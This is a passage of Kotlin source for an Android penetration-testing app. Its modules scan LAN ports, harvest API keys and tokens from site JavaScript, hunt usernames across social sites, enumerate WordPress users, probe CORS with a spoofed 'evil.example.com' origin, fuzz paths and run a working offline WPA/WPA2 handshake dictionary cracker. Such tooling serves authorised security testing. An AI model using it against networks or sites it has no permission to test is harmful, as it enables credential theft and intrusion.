                put("provider_guess", providerGuess ?: JSONObject.NULL)
                put("proxy_or_vpn", apiProxy)
                put("tor_exit", isTorExit)
                put("reasons", JSONArray().also { a -> reasons.distinct().forEach { a.put(it) } })
            })
        }
    }

    // org.json lanca exception ao serializar NaN/Infinity, entao so grava lat/lon
    // quando a fonte de fato devolveu coordenadas validas.
    private fun JSONObject.putLatLon(lat: Double, lon: Double) {
        if (!lat.isNaN() && !lon.isNaN()) {
            put("lat", lat)
            put("lon", lon)
        }
    }

    private fun ipInfoSourceIpApiCom(ip: String): JSONObject? = try {
        val (code, body) = httpGet(
            "http://ip-api.com/json/$ip?fields=status,country,regionName,city,isp,org,as,asname,reverse,proxy,hosting,mobile,lat,lon",
            10000
        )
        val j = JSONObject(body)
        if (code != 200 || j.optString("status") != "success") null else JSONObject().apply {
            put("source", "ip-api.com")
            put("country", j.optString("country"))
            put("region", j.optString("regionName"))
            put("city", j.optString("city"))
            put("isp", j.optString("isp"))
            put("org", j.optString("org"))
            put("asn", j.optString("as"))
            put("asname", j.optString("asname"))
            put("reverse", j.optString("reverse"))
            putLatLon(j.optDouble("lat"), j.optDouble("lon"))
            put("hosting", j.optBoolean("hosting", false))
            put("proxy", j.optBoolean("proxy", false))
            put("mobile", j.optBoolean("mobile", false))
        }
    } catch (_: Exception) {
        null
    }

    private fun ipInfoSourceIpWhoIs(ip: String): JSONObject? = try {
        val (code, body) = httpGet("https://ipwho.is/$ip", 10000)
        val j = JSONObject(body)
        if (code != 200 || !j.optBoolean("success", true)) null else {
            val conn = j.optJSONObject("connection")
            JSONObject().apply {
                put("source", "ipwho.is")
                put("country", j.optString("country"))
                put("region", j.optString("region"))
                put("city", j.optString("city"))
                put("isp", conn?.optString("isp") ?: "")
                put("org", conn?.optString("org") ?: "")
                put("asn", conn?.let { "AS" + it.optInt("asn") } ?: "")
                putLatLon(j.optDouble("latitude"), j.optDouble("longitude"))
            }
        }
    } catch (_: Exception) {
        null
    }

    private fun ipInfoSourceIpApiCo(ip: String): JSONObject? = try {
        val (code, body) = httpGet("https://ipapi.co/$ip/json/", 10000)
        val j = JSONObject(body)
        if (code != 200 || j.has("error")) null else JSONObject().apply {
            put("source", "ipapi.co")
            put("country", j.optString("country_name"))
            put("region", j.optString("region"))
            put("city", j.optString("city"))
            put("isp", j.optString("org"))
            put("org", j.optString("org"))
            put("asn", j.optString("asn"))
            putLatLon(j.optDouble("latitude"), j.optDouble("longitude"))
        }
    } catch (_: Exception) {
        null
    }

    private fun ipInfoSourceFreeIpApi(ip: String): JSONObject? = try {
        val (code, body) = httpGet("https://freeipapi.com/api/json/$ip", 10000)
        val j = JSONObject(body)
        if (code != 200) null else JSONObject().apply {
            put("source", "freeipapi.com")
            put("country", j.optString("countryName"))
            put("region", j.optString("regionName"))
            put("city", j.optString("cityName"))
            put("isp", "")
            put("org", "")
            put("asn", "")
            putLatLon(j.optDouble("latitude"), j.optDouble("longitude"))
            put("proxy", j.optBoolean("isProxy", false))
        }
    } catch (_: Exception) {
        null
    }

    // Onionoo e a API oficial do Tor Project para consultar relays/exit nodes
    // atuais por IP - uso pretendido pelo proprio projeto, nao e scraping.
    private fun ipInfoTorCheck(ip: String): Boolean = try {
        val (code, body) = httpGet("https://onionoo.torproject.org/summary?search=$ip", 8000)
        if (code != 200) false else (JSONObject(body).optJSONArray("relays")?.length() ?: 0) > 0
    } catch (_: Exception) {
        false
    }

    // ----------------------------------------------------- Crawler + minerador JS
    private val secretPatterns = linkedMapOf(
        "AWS Access Key" to Regex("""AKIA[0-9A-Z]{16}"""),
        "Google API Key" to Regex("""AIza[0-9A-Za-z_\-]{35}"""),
        "Slack Token" to Regex("""xox[baprs]-[0-9A-Za-z-]{10,}"""),
        "JWT" to Regex("""eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{6,}"""),
        "Segredo generico" to Regex("""(?i)(api[_-]?key|apikey|secret|token)["']?\s*[:=]\s*["'][A-Za-z0-9_\-]{16,}["']""")
    )

    private fun crawl(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val (code, html) = httpGet(url, 15000, "Mozilla/5.0 (PenToolkit)")
        if (html.isEmpty()) throw IllegalStateException("Nao foi possivel obter a pagina (HTTP $code).")

        val base = URL(url)
        val host = base.host

        val links = sortedSetOf<String>()
        Regex("""(?i)href\s*=\s*["']([^"'#]+)""").findAll(html).forEach {
            absolutize(base, it.groupValues[1].trim())?.let { u -> links.add(u) }
        }
        val jsFiles = sortedSetOf<String>()
        Regex("""(?i)src\s*=\s*["']([^"']+\.js[^"']*)""").findAll(html).forEach {
            absolutize(base, it.groupValues[1].trim())?.let { u -> jsFiles.add(u) }
        }
        val emails = sortedSetOf<String>()
        Regex("""[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}""").findAll(html).forEach {
            emails.add(it.value.lowercase())
        }
        val forms = JSONArray()
        Regex("""(?i)<form[^>]*>""").findAll(html).forEach {
            val tag = it.value
            val action = Regex("""(?i)action\s*=\s*["']([^"']*)""").find(tag)?.groupValues?.get(1) ?: ""
            val method = Regex("""(?i)method\s*=\s*["']([^"']*)""").find(tag)?.groupValues?.get(1) ?: "GET"
            forms.put(JSONObject().apply {
                put("action", absolutize(base, action) ?: action)
                put("method", method.uppercase().ifEmpty { "GET" })
            })
        }

        // Minera os primeiros arquivos JS por endpoints e segredos.
        val endpoints = sortedSetOf<String>()
        val secrets = JSONArray()
        for (jsUrl in jsFiles.take(8)) {
            try {
                val (_, jsBody) = httpGet(jsUrl, 12000)
                if (jsBody.isEmpty()) continue
                Regex("""["'](/[A-Za-z0-9_?&=./\-]{2,}|https?://[^"'\s]{6,})["']""").findAll(jsBody).forEach {
                    val e = it.groupValues[1]
                    if (e.length in 3..120 && (e.startsWith("/") || e.contains(host))) endpoints.add(e)
                }
                for ((name, re) in secretPatterns) {
                    re.find(jsBody)?.let { m ->
                        secrets.put(JSONObject().apply {
                            put("type", name); put("match", m.value.take(80)); put("file", jsUrl)
                        })
                    }
                }
            } catch (_: Exception) {
            }
        }

        return JSONObject().apply {
            put("url", url)
            put("links", JSONArray().also { a -> links.take(200).forEach { a.put(it) } })
            put("js_files", JSONArray().also { a -> jsFiles.forEach { a.put(it) } })
            put("emails", JSONArray().also { a -> emails.forEach { a.put(it) } })
            put("forms", forms)
            put("endpoints", JSONArray().also { a -> endpoints.take(200).forEach { a.put(it) } })
            put("secrets", secrets)
        }
    }

    // -------------------------------------------------- Descoberta da rede local
    private fun landiscover(): JSONObject {
        val localIp = localIPv4()
            ?: throw IllegalStateException("Nao conectado a uma rede local (ligue o WiFi).")
        val prefix = localIp.substringBeforeLast(".")

        val pub = JSONObject()
        try {
            val (c, b) = httpGet("http://ip-api.com/json/?fields=status,query,isp,org,country,city", 10000)
            if (c == 200) {
                val j = JSONObject(b)
                if (j.optString("status") == "success") {
                    pub.put("ip", j.optString("query")); pub.put("isp", j.optString("isp"))
                    pub.put("org", j.optString("org")); pub.put("country", j.optString("country"))
                    pub.put("city", j.optString("city"))
                }
            }
        } catch (_: Exception) {
        }

        val probePorts = listOf(80, 443, 22, 445, 139, 8080, 8443, 62078, 5555, 9100, 631, 53, 21, 23, 3389, 1900)
        val hosts = JSONArray()
        val futures = (1..254).map { i ->
            pool.submit<JSONObject?> {
                val ip = "$prefix.$i"
                val openp = mutableListOf<Int>()
                for (port in probePorts) {
                    try {
                        Socket().use { s -> s.connect(InetSocketAddress(ip, port), 350); openp.add(port) }
                    } catch (_: Exception) {
                    }
                }
                if (openp.isEmpty()) null
                else {
                    var name = ""
                    try {
                        val cn = InetAddress.getByName(ip).canonicalHostName
                        if (cn != ip) name = cn
                    } catch (_: Exception) {
                    }
                    JSONObject().apply {
                        put("ip", ip)
                        put("hostname", name)
                        put("ports", JSONArray(openp))
                        put("guess", deviceGuess(openp))
                    }
                }
            }
        }
        futures.mapNotNull { it.get() }
            .sortedBy { it.getString("ip").substringAfterLast(".").toIntOrNull() ?: 0 }
            .forEach { hosts.put(it) }

        return JSONObject().apply {
            put("local_ip", localIp)
            put("subnet", "$prefix.0/24")
            put("public", pub)
            put("hosts", hosts)
            put("count", hosts.length())
        }
    }

    private fun deviceGuess(ports: List<Int>): String = when {
        9100 in ports || 631 in ports -> "Impressora"
        62078 in ports -> "iPhone/iPad"
        5555 in ports -> "Android (ADB)"
        445 in ports || 139 in ports -> "Windows/SMB"
        3389 in ports -> "Windows (RDP)"
        1900 in ports -> "UPnP/IoT"
        22 in ports && (80 in ports || 443 in ports) -> "Linux/servidor"
        80 in ports || 443 in ports || 8080 in ports -> "Web/roteador"
        else -> "—"
    }

    // ----------------------------------------------------------- Caca de username
    private val usernameSites = linkedMapOf(
        "GitHub" to "https://github.com/{u}",
        "GitLab" to "https://gitlab.com/{u}",
        "Instagram" to "https://www.instagram.com/{u}/",
        "Twitter/X" to "https://twitter.com/{u}",
        "TikTok" to "https://www.tiktok.com/@{u}",
        "Reddit" to "https://www.reddit.com/user/{u}",
        "YouTube" to "https://www.youtube.com/@{u}",
        "Twitch" to "https://www.twitch.tv/{u}",
        "Pinterest" to "https://www.pinterest.com/{u}/",
        "Telegram" to "https://t.me/{u}",
        "Steam" to "https://steamcommunity.com/id/{u}",
        "Medium" to "https://medium.com/@{u}",
        "SoundCloud" to "https://soundcloud.com/{u}",
        "Vimeo" to "https://vimeo.com/{u}",
        "Dev.to" to "https://dev.to/{u}",
        "Keybase" to "https://keybase.io/{u}",
        "Replit" to "https://replit.com/@{u}",
        "About.me" to "https://about.me/{u}",
        "Patreon" to "https://www.patreon.com/{u}",
        "Behance" to "https://www.behance.net/{u}",
        "Flickr" to "https://www.flickr.com/people/{u}",
        "Gravatar" to "https://en.gravatar.com/{u}",
        "HackerNews" to "https://news.ycombinator.com/user?id={u}"
    )

    private fun usernameHunt(p: JSONObject): JSONObject {
        val user = p.optString("username").trim().removePrefix("@")
        if (user.isEmpty()) throw IllegalArgumentException("Informe um username.")
        val enc = java.net.URLEncoder.encode(user, "UTF-8")
        val found = JSONArray()
        val results = usernameSites.entries.map { (site, tmpl) ->
            pool.submit<JSONObject?> {
                val u = tmpl.replace("{u}", enc)
                try {
                    val conn = openConn(u)
                    conn.requestMethod = "GET"
                    conn.instanceFollowRedirects = false
                    conn.connectTimeout = 8000; conn.readTimeout = 8000
                    conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
                    val code = conn.responseCode
                    conn.disconnect()
                    if (code == 200) JSONObject().apply { put("site", site); put("url", u) } else null
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedBy { it.getString("site") }
        results.forEach { found.put(it) }
        return JSONObject().apply {
            put("username", user); put("tested", usernameSites.size); put("found", found)
        }
    }

    // -------------------------------------------------------------- Auditor TLS
    private fun tlsAudit(p: JSONObject): JSONObject {
        var input = p.optString("url").trim().removePrefix("https://").removePrefix("http://").trimEnd('/')
        val host = input.substringBefore('/').substringBefore(':')
        if (host.isEmpty()) throw IllegalArgumentException("Informe um host.")
        val port = 443
        val result = JSONObject().apply { put("host", host); put("port", port) }

        val ctx = SSLContext.getInstance("TLS")
        ctx.init(null, arrayOf(TrustAllManager()), java.security.SecureRandom())
        (ctx.socketFactory.createSocket() as javax.net.ssl.SSLSocket).use { socket ->
            socket.connect(InetSocketAddress(host, port), 8000)
            socket.soTimeout = 8000
            socket.startHandshake()
            val session = socket.session
            result.put("protocol", session.protocol)
            result.put("cipher", session.cipherSuite)
            val certs = session.peerCertificates
            if (certs.isNotEmpty() && certs[0] is java.security.cert.X509Certificate) {
                val c = certs[0] as java.security.cert.X509Certificate
                result.put("subject", c.subjectDN.name)
                result.put("issuer", c.issuerDN.name)
                result.put("not_after", c.notAfter.toString())
                result.put("self_signed", c.subjectDN == c.issuerDN)
                result.put("expired", c.notAfter.before(java.util.Date()))
                val pub = c.publicKey
                if (pub is java.security.interfaces.RSAPublicKey) result.put("key_bits", pub.modulus.bitLength())
                try {
                    val sanArr = JSONArray()
                    c.subjectAlternativeNames?.forEach { e -> if (e.size >= 2) sanArr.put(e[1].toString()) }
                    result.put("san", sanArr)
                } catch (_: Exception) {
                }
            }
        }

        // Testa quais versoes o servidor aceita (limitado ao que o Android suporta).
        val supported = JSONArray()
        val weak = JSONArray()
        for (proto in listOf("SSLv3", "TLSv1", "TLSv1.1", "TLSv1.2", "TLSv1.3")) {
            try {
                val c2 = SSLContext.getInstance("TLS")
                c2.init(null, arrayOf(TrustAllManager()), java.security.SecureRandom())
                val s = c2.socketFactory.createSocket() as javax.net.ssl.SSLSocket
                s.enabledProtocols = arrayOf(proto)
                s.connect(InetSocketAddress(host, port), 5000)
                s.soTimeout = 5000
                s.startHandshake()
                s.close()
                supported.put(proto)
                if (proto in listOf("SSLv3", "TLSv1", "TLSv1.1")) weak.put(proto)
            } catch (_: Exception) {
            }
        }
        result.put("protocols_supported", supported)
        result.put("protocols_weak", weak)
        return result
    }

    // ------------------------------------------------------- Subdomain takeover
    private val takeoverFingerprints = listOf(
        "There isn't a GitHub Pages site here" to "GitHub Pages",
        "NoSuchBucket" to "AWS S3",
        "The specified bucket does not exist" to "AWS S3",
        "herokucdn.com/error-pages/no-such-app.html" to "Heroku",
        "No Such App" to "Heroku",
        "The request could not be satisfied" to "CloudFront",
        "Fastly error: unknown domain" to "Fastly",
        "Sorry, We Couldn't Find That Page" to "Zendesk/Desk",
        "project not found" to "Surge.sh",
        "Repository not found" to "GitHub",
        "The site you were looking for couldn't be found" to "Tumblr",
        "Unrecognized domain" to "Mashery",
        "This UserVoice subdomain is currently available" to "UserVoice",
        "Domain uses DO name servers with no records" to "DigitalOcean"
    )

    private fun takeover(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("url"))
        val out = JSONObject().apply { put("domain", domain) }
        var cname = ""
        try {
            val recs = Lookup(domain, Type.CNAME).run()
            if (recs != null && recs.isNotEmpty()) cname = recs[0].rdataToString()
        } catch (_: Exception) {
        }
        out.put("cname", cname)
        var vulnerable = false; var service = ""; var evidence = ""
        try {
            val (code, body) = httpGet("http://$domain", 12000, "Mozilla/5.0 (PenToolkit)")
            out.put("http_status", code)
            for ((fp, svc) in takeoverFingerprints) {
                if (body.contains(fp, ignoreCase = true)) {
                    vulnerable = true; service = svc; evidence = fp; break
                }
            }
        } catch (_: Exception) {
        }
        out.put("vulnerable", vulnerable)
        out.put("service", service)
        out.put("evidence", evidence)
        return out
    }

    // ----------------------------------------------------------- Scanner de CMS
    private fun cmsScan(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val root = url.trimEnd('/')
        val out = JSONObject().apply { put("url", root) }

        val (_, home) = httpGet(root, 12000, "Mozilla/5.0 (PenToolkit)")
        var cms = "desconhecido"; var version = ""
        when {
            home.contains("wp-content") || home.contains("wp-includes") -> cms = "WordPress"
            home.contains("/media/jui/") || home.contains("Joomla") -> cms = "Joomla"
            home.contains("sites/default/files") || home.contains("Drupal") -> cms = "Drupal"
        }
        Regex("""(?i)<meta name=["']generator["'] content=["']WordPress ([0-9.]+)""").find(home)?.let {
            version = it.groupValues[1]; cms = "WordPress"
        }
        out.put("cms", cms)
        out.put("version", version)

        val users = JSONArray()
        if (cms == "WordPress") {
            try {
                val (code, body) = httpGet("$root/wp-json/wp/v2/users", 12000, "Mozilla/5.0 (PenToolkit)")
                if (code == 200 && body.trim().startsWith("[")) {
                    val arr = JSONArray(body)
                    for (i in 0 until arr.length()) {
                        val u = arr.getJSONObject(i)
                        users.put(JSONObject().apply {
                            put("id", u.optInt("id")); put("name", u.optString("name")); put("slug", u.optString("slug"))
                        })
                    }
                }
            } catch (_: Exception) {
            }
        }
        out.put("users", users)
        return out
    }

    // --------------------------------------------------------- Sondas misconfig
    private fun misconfig(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val findings = JSONArray()

        // CORS: reflete Origin arbitraria?
        try {
            val conn = openConn(url)
            conn.requestMethod = "GET"
            conn.setRequestProperty("Origin", "https://evil.example.com")
            conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
            conn.connectTimeout = 10000; conn.readTimeout = 10000
            conn.responseCode
            val acao = conn.getHeaderField("Access-Control-Allow-Origin")
            val acc = conn.getHeaderField("Access-Control-Allow-Credentials")
            conn.disconnect()
            if (acao == "https://evil.example.com" || acao == "*") {
                findings.put(JSONObject().apply {
                    put("issue", "CORS permissivo")
                    put("severity", if (acc == "true" && acao != "*") "alto" else "medio")
                    put("detail", "Access-Control-Allow-Origin: $acao" + if (acc == "true") " (com credenciais)" else "")
                })
            }
        } catch (_: Exception) {
        }

        // Metodos HTTP permitidos (OPTIONS).
        try {
            val conn = openConn(url)
            conn.requestMethod = "OPTIONS"
            conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
            conn.connectTimeout = 10000; conn.readTimeout = 10000
            conn.responseCode
            val allow = conn.getHeaderField("Allow") ?: conn.getHeaderField("Access-Control-Allow-Methods")
            conn.disconnect()
            if (!allow.isNullOrBlank()) {
                val risky = listOf("PUT", "DELETE", "TRACE", "PATCH").filter { allow.contains(it, true) }
                findings.put(JSONObject().apply {
                    put("issue", "Metodos HTTP permitidos")
                    put("severity", if (risky.isNotEmpty()) "medio" else "info")
                    put("detail", allow + if (risky.isNotEmpty()) "  (arriscados: ${risky.joinToString(", ")})" else "")
                })
            }
        } catch (_: Exception) {
        }
        return JSONObject().apply { put("url", url); put("findings", findings) }
    }

    // --------------------------------------------------- HTTP Repeater (mini-Burp)
    private fun httpReq(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val method = p.optString("method", "GET").uppercase()
        val headersRaw = p.optString("headers")
        val body = p.optString("body")

        val conn = openConn(url)
        conn.requestMethod = method
        conn.instanceFollowRedirects = false
        conn.connectTimeout = 15000; conn.readTimeout = 15000
        conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
        headersRaw.split("\n").forEach { line ->
            val idx = line.indexOf(":")
            if (idx > 0) {
                val k = line.substring(0, idx).trim()
                val v = line.substring(idx + 1).trim()
                if (k.isNotEmpty()) try { conn.setRequestProperty(k, v) } catch (_: Exception) {}
            }
        }
        if (body.isNotEmpty() && method in listOf("POST", "PUT", "PATCH", "DELETE")) {
            conn.doOutput = true
            conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
        }
        val code = conn.responseCode
        val msg = conn.responseMessage ?: ""
        val respHeaders = JSONObject()
        conn.headerFields.forEach { (k, v) -> if (k != null) respHeaders.put(k, v.joinToString(", ")) }
        val stream = if (code in 200..399) conn.inputStream else (conn.errorStream ?: conn.inputStream)
        val respBody = try { stream.readBytes().toString(Charsets.UTF_8).take(20000) } catch (_: Exception) { "" }
        conn.disconnect()
        return JSONObject().apply {
            put("status", code); put("message", msg); put("headers", respHeaders); put("body", respBody)
        }
    }

    // ----------------------------------------------------------------- Netcat
    private fun netcat(p: JSONObject): JSONObject {
        val host = cleanHost(p.optString("host"))
        val port = p.optInt("port", 0)
        if (host.isEmpty() || port !in 1..65535) throw IllegalArgumentException("Host ou porta invalidos.")
        var data = p.optString("data")
        if (p.optBoolean("crlf", false)) data += "\r\n"
        Socket().use { s ->
            s.connect(InetSocketAddress(host, port), 8000)
            s.soTimeout = 5000
            if (data.isNotEmpty()) {
                s.getOutputStream().write(data.toByteArray(Charsets.UTF_8))
                s.getOutputStream().flush()
            }
            val buf = ByteArray(8192)
            val sb = StringBuilder()
            try {
                while (true) {
                    val n = s.getInputStream().read(buf)
                    if (n < 0) break
                    sb.append(String(buf, 0, n, Charsets.UTF_8))
                    if (sb.length > 16000) break
                }
            } catch (_: Exception) {
            }
            return JSONObject().apply { put("host", host); put("port", port); put("response", sb.toString()) }
        }
    }

    // ------------------------------------------------------------------- Fuzzer
    private fun fuzz(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"
        val words = p.optJSONArray("words") ?: JSONArray()
        if (words.length() == 0) throw IllegalArgumentException("Wordlist vazia.")
        val hasFuzz = url.contains("FUZZ")
        val list = (0 until words.length()).map { words.getString(it) }.filter { it.isNotBlank() }
        val interesting = setOf(200, 201, 204, 301, 302, 307, 401, 403, 405, 500)
        val found = JSONArray()
        val results = list.map { w ->
            pool.submit<JSONObject?> {
                val target = if (hasFuzz) url.replace("FUZZ", w) else url.trimEnd('/') + "/" + w.trimStart('/')
                try {
                    val conn = openConn(target)
                    conn.requestMethod = "GET"
                    conn.instanceFollowRedirects = false
                    conn.connectTimeout = 6000; conn.readTimeout = 6000
                    conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
                    val code = conn.responseCode
                    val len = conn.contentLength
                    conn.disconnect()
                    if (code in interesting)
                        JSONObject().apply {
                            put("word", w); put("url", target); put("status", code); put("size", if (len >= 0) len else 0)
                        }
                    else null
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedWith(compareBy({ it.getInt("status") }, { it.getString("word") }))
        results.forEach { found.put(it) }
        return JSONObject().apply { put("url", url); put("tested", list.size); put("found", found) }
    }

    // --------------------------------------------------------------- Relatorio
    private fun saveReport(p: JSONObject): JSONObject {
        val filename = p.optString("filename").ifBlank { "pentoolkit-report.txt" }
            .replace(Regex("[^A-Za-z0-9._-]"), "_")
        val content = p.optString("content")
        val ctx = webView.context.applicationContext
        val dir = java.io.File(ctx.getExternalFilesDir(null), "reports")
        dir.mkdirs()
        val file = java.io.File(dir, filename)
        file.writeText(content, Charsets.UTF_8)
        return JSONObject().apply { put("path", file.absolutePath); put("bytes", content.toByteArray().size) }
    }

    // ------------------------------------------- Deteccao de versao de servico
    // Sonda protocolar (banner/handshake) para identificar produto+versao,
    // montando a query ideal para buscar CVEs na NVD.
    private fun serviceDetect(p: JSONObject): JSONObject {
        val host = cleanHost(p.optString("host"))
        val port = p.optInt("port", 0)
        if (host.isEmpty() || port !in 1..65535) throw IllegalArgumentException("Host ou porta invalidos.")
        val ip = try { InetAddress.getByName(host).hostAddress ?: host } catch (e: Exception) { host }
        val service = commonPorts[port] ?: "desconhecido"

        var banner = ""
        var product = ""
        var version = ""

        val httpPorts = setOf(80, 3000, 5000, 8000, 8080)
        val httpsPorts = setOf(443, 8443)
        try {
            when {
                port in httpPorts || port in httpsPorts -> {
                    val scheme = if (port in httpsPorts) "https" else "http"
                    val conn = openConn("$scheme://$host:$port/")
                    conn.requestMethod = "HEAD"
                    conn.instanceFollowRedirects = false
                    conn.connectTimeout = 6000; conn.readTimeout = 6000
                    conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
                    conn.responseCode
                    val server = conn.getHeaderField("Server")
                    val powered = conn.getHeaderField("X-Powered-By")
                    conn.disconnect()
                    banner = listOfNotNull(server, powered).joinToString(" | ")
                }
                port == 6379 -> {
                    banner = socketProbe(ip, port, "INFO server\r\n")
                    Regex("""redis_version:([\d.]+)""").find(banner)?.let {
                        product = "redis"; version = it.groupValues[1]
                    }
                }
                port == 3306 -> {
                    val v = mysqlVersion(ip, port)
                    if (v.isNotEmpty()) { banner = v; product = "mysql"; version = v }
                }
                else -> banner = socketProbe(ip, port, null)
            }
        } catch (_: Exception) {
        }

        if (product.isEmpty() && banner.isNotEmpty()) {
            val pv = parseVersion(banner); product = pv.first; version = pv.second
        }
        val qver = Regex("""\d+\.\d+""").find(version)?.value ?: version
        val query = when {
            product.isNotEmpty() && qver.isNotEmpty() -> "$product $qver"
            product.isNotEmpty() -> product
            else -> cveHintForPort(port)
        }

        return JSONObject().apply {
            put("host", host); put("port", port); put("service", service)
            put("banner", banner.take(300)); put("product", product); put("version", version)
            put("query", query)
        }
    }

    private fun socketProbe(ip: String, port: Int, send: String?): String {
        Socket().use { s ->
            s.connect(InetSocketAddress(ip, port), 4000)
            s.soTimeout = 3000
            if (send != null) {
                s.getOutputStream().write(send.toByteArray()); s.getOutputStream().flush()
            }
            val buf = ByteArray(2048)
            val n = try { s.getInputStream().read(buf) } catch (e: Exception) { -1 }
            return if (n > 0) String(buf, 0, n, Charsets.ISO_8859_1).trim() else ""
        }
    }

    private fun mysqlVersion(ip: String, port: Int): String {
        Socket().use { s ->
            s.connect(InetSocketAddress(ip, port), 4000)
            s.soTimeout = 3000
            val buf = ByteArray(256)
            val n = s.getInputStream().read(buf)
            if (n > 6) {
                val sb = StringBuilder()
                var i = 5  // 3 bytes len + 1 seq + 1 protocolo, entao a versao (null-terminated)
                while (i < n && buf[i].toInt() != 0) { sb.append((buf[i].toInt() and 0xff).toChar()); i++ }
                return sb.toString()
            }
            return ""
        }
    }

    private fun parseVersion(banner: String): Pair<String, String> {
        Regex("""SSH-[\d.]+-([A-Za-z0-9_.+-]+)""").find(banner)?.let {
            val tok = it.groupValues[1]
            Regex("""([A-Za-z]+)[_/ ]?([\d][\w.]*)""").find(tok)?.let { m ->
                return Pair(m.groupValues[1], m.groupValues[2])
            }
            return Pair(tok, "")
        }
        Regex("""([A-Za-z][A-Za-z0-9_+-]{1,30})[/ ]v?(\d+\.\d[\w.]*)""").find(banner)?.let {
            return Pair(it.groupValues[1], it.groupValues[2])
        }
        return Pair("", "")
    }

    private fun cveHintForPort(port: Int): String = when (port) {
        445, 139 -> "microsoft smb"
        3389 -> "microsoft remote desktop"
        1433 -> "microsoft sql server"
        5432 -> "postgresql"
        27017 -> "mongodb"
        9200 -> "elasticsearch"
        5900 -> "vnc"
        21 -> "ftp server"
        22 -> "openssh"
        else -> commonPorts[port] ?: ""
    }

    // -------------------------------------------- WPA/WPA2 handshake cracker
    // Ataque de dicionario OFFLINE contra um handshake ja capturado (formato
    // hashcat 22000). Nao captura nada - so processa o que voce importa.
    // Suporta PMKID (tipo 01) e EAPOL/MIC (tipo 02, keyver 1=MD5 / 2=SHA1).
    private fun wpaCrack(p: JSONObject, callId: String): JSONObject {
        val hashLine = p.optString("hash").lineSequence()
            .map { it.trim() }.firstOrNull { it.startsWith("WPA*") }
            ?: throw IllegalArgumentException("Cole uma linha no formato hashcat 22000 (comeca com WPA*).")
        val f = hashLine.split("*")
        if (f.size < 6) throw IllegalArgumentException("Linha 22000 invalida.")

        val type = f[1]
        val target = hexToBytes(f[2])
        val macAp = hexToBytes(f[3])
        val macSta = hexToBytes(f[4])
        val essid = String(hexToBytes(f[5]), Charsets.UTF_8)
        val salt = essid.toByteArray(Charsets.UTF_8)

        val words0 = p.optJSONArray("words") ?: JSONArray()
        val words = (0 until words0.length()).map { words0.getString(it) }
            .filter { it.length in 8..63 }
        if (words.isEmpty())
            throw IllegalArgumentException("Wordlist vazia (senhas WPA tem 8 a 63 caracteres).")

        // Pre-computa dados do handshake EAPOL.
        var keyver = 2
        var eapolZero = ByteArray(0)
        var ptkData = ByteArray(0)
        if (type == "02") {
            if (f.size < 8) throw IllegalArgumentException("Handshake EAPOL incompleto.")
            val anonce = hexToBytes(f[6])
            val eapol = hexToBytes(f[7])
            if (eapol.size < 97) throw IllegalArgumentException("Frame EAPOL curto demais.")
            keyver = eapol[6].toInt() and 0x07
            val snonce = eapol.copyOfRange(17, 49)
            eapolZero = eapol.copyOf()
            for (i in 81 until 97) eapolZero[i] = 0
            ptkData = minMax(macAp, macSta) + minMax(anonce, snonce)
        }
        val pmkName = "PMK Name".toByteArray(Charsets.US_ASCII)

        val total = words.size
        val counter = AtomicInteger(0)
        val result = AtomicReference<String?>(null)
        val nThreads = 8
        val chunkSize = (total + nThreads - 1) / nThreads
        val futures = words.chunked(chunkSize).map { chunk ->
            pool.submit {
                for (w in chunk) {
                    if (result.get() != null) break
                    val pmk = pbkdf2(w, salt)
                    val ok = if (type == "01") {
                        hmac("HmacSHA1", pmk, pmkName + macAp + macSta).copyOf(16).contentEquals(target)
                    } else {
                        val kck = prf512(pmk, ptkData).copyOf(16)
                        val mic = when (keyver) {
                            1 -> hmac("HmacMD5", kck, eapolZero).copyOf(16)
                            2 -> hmac("HmacSHA1", kck, eapolZero).copyOf(16)
                            else -> ByteArray(0)
                        }
                        mic.isNotEmpty() && mic.contentEquals(target)
                    }
                    val done = counter.incrementAndGet()
                    if (done % 200 == 0) postCrackProgress(done, total)
                    if (ok) { result.set(w); break }
                }
            }
        }
        futures.forEach { it.get() }
        postCrackProgress(counter.get(), total)

        val pw = result.get()
        return JSONObject().apply {
            put("essid", essid)
            put("type", if (type == "01") "PMKID" else "EAPOL")
            put("keyver", keyver)
            put("tested", counter.get())
            put("total", total)
            put("found", pw != null)
            if (pw != null) put("password", pw)
            if (type == "02" && keyver == 3) put("warning", "keyver 3 (AES-CMAC) nao suportado neste build.")
        }
    }

    private fun postCrackProgress(done: Int, total: Int) {
        webView.post {
            webView.evaluateJavascript("window.__crackProgress&&window.__crackProgress($done,$total)", null)
        }
    }

    private fun pbkdf2(pass: String, salt: ByteArray): ByteArray {
        val spec = PBEKeySpec(pass.toCharArray(), salt, 4096, 256)
        return SecretKeyFactory.getInstance("PBKDF2WithHmacSHA1").generateSecret(spec).encoded
    }

    private fun hmac(alg: String, key: ByteArray, data: ByteArray): ByteArray {
        val mac = Mac.getInstance(alg)
        mac.init(SecretKeySpec(key, alg))
